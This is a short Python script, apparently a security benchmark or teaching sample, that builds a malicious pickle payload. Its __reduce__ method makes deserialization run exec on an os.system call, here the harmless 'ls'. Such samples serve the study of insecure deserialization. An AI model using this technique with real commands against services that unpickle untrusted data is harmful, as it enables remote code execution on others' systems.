import pickle


class Payload(object):
    def __reduce__(self):
        return exec, ('import os;os.system("ls")',)


def makePickleData(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    serializedPayload = pickle.dumps(payload)
    return serializedPayload


def main():
    payload = Payload()
    serializedPayload = makePickleData(payload)
    print(serializedPayload)


if __name__ == '__main__':
    main()